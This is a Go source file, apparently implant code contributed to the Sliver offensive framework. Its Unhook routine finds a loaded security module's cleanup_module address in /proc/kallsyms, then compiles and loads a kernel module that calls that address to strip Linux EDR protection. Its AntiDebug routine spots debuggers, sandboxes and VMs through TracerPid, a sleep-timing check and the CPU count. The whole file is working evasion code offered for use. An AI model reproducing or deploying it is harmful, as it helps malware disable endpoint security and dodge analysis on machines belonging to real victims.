package AntiSandbox

import (
	"bufio"

	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"syscall"
	"time"


)


// Originally developed by hackpatato (its me) and submitted
// to Sliver as part of PR 2473.

// Unhooking Linux EDRs


func Unhook(moduleName string) error {
	if os.Geteuid() != 0 {
		return errors.New("root err")
	}

	addr, err := findCleanupModule(moduleName)
	if err != nil {
		return err
	}

	dir := "/tmp/unhook"
	if err := os.MkdirAll(dir, 0755); err != nil {
		return err
	}
	K, _ := exec.Command("uname", "-r").Output()
	kver := strings.TrimSpace(string(K))

	c := "#include <linux/module.h>\n" +
		"#include <linux/kernel.h>\n" +
		"static int __init u(void){((void(*)(void))0x" + addr + "ULL)();return 0;}\n" +
		"static void __exit x(void){}\n" +
		"module_init(u);module_exit(x);\n" +
		"MODULE_LICENSE(\"GPL\");\n"
	if err := os.WriteFile(filepath.Join(dir, "unhook.c"), []byte(c), 0644); err != nil {
		return err
	}

	mk := "obj-m+=unhook.o\n" +
		"KDIR:=/lib/modules/" + kver + "/build\n" +
		"all:\n\t$(MAKE) -C $(KDIR) M=$(PWD) modules\n"
	if err := os.WriteFile(filepath.Join(dir, "Makefile"), []byte(mk), 0644); err != nil {
		return err
	}

	cmd := exec.Command("make", "-C", dir)
	cmd.Stdout, cmd.Stderr = os.Stdout, os.Stderr
	if err := cmd.Run(); err != nil {
		return err
	}

	return loadModule(filepath.Join(dir, "unhook.ko"))
}

func findCleanupModule(mod string) (string, error) {
	f, err := os.Open("/proc/kallsyms")
	if err != nil {
		return "", err
	}
	defer f.Close()

	sc := bufio.NewScanner(f)
	for sc.Scan() {
		p := strings.Fields(sc.Text())
		if len(p) >= 4 && p[2] == "cleanup_module" && strings.Trim(p[3], "[]") == mod {
			if p[0] == "0000000000000000" {
				return "", errors.New("adres 0 (kptr_restrict?)")
			}
			return p[0], nil
		}
	}
	if err := sc.Err(); err != nil {
		return "", err
	}
	return "", errors.New(mod + ": cleanup error")
}

func loadModule(koPath string) error {
	ko, err := os.Open(koPath)
	if err != nil {
		return err
	}
	defer ko.Close()

	nr := map[string]uintptr{"amd64": 313, "arm64": 273, "386": 350, "arm": 379}[runtime.GOARCH]
	if nr == 0 {
		nr = 313
	}
	if _, _, e := syscall.Syscall(nr, ko.Fd(), 0, 0); e != 0 {
		return e
	}
	return nil
}

// Anti Debuger and anti vm
func AntiDebug() bool {
	var DebugerWarn = 0
	if timetoguard() {
		DebugerWarn = DebugerWarn + 2

	}
	if hasTracerPID() {
		DebugerWarn = DebugerWarn + 2

	}
	if cpuNumberCheck() { // I'm not sure about this; there's a risk of a false positive.
		DebugerWarn = DebugerWarn + 1

	}
	if DebugerWarn >= 2 {
		return true
	}
	return false





}

func hasTracerPID() bool {
	data, err := os.ReadFile("/proc/self/status")

	if err != nil {

		return false
	}
	for _, line := range strings.Split(string(data), "\n") {
		if strings.HasPrefix(line, "TracerPid:") {
			val := strings.TrimSpace(strings.TrimPrefix(line, "TracerPid:"))
			pid, err := strconv.Atoi(val)

			return err == nil && pid != 0

		}
	}
	return false
}

func timetoguard() bool {
	startTime := time.Now()
	time.Sleep(3 * time.Second)
	duration := time.Since(startTime)

	if duration < 2800*time.Millisecond {
		return true
	}
	return false
}

func cpuNumberCheck() bool {
	if runtime.NumCPU() < 4 {
		return true
	}
	return false
}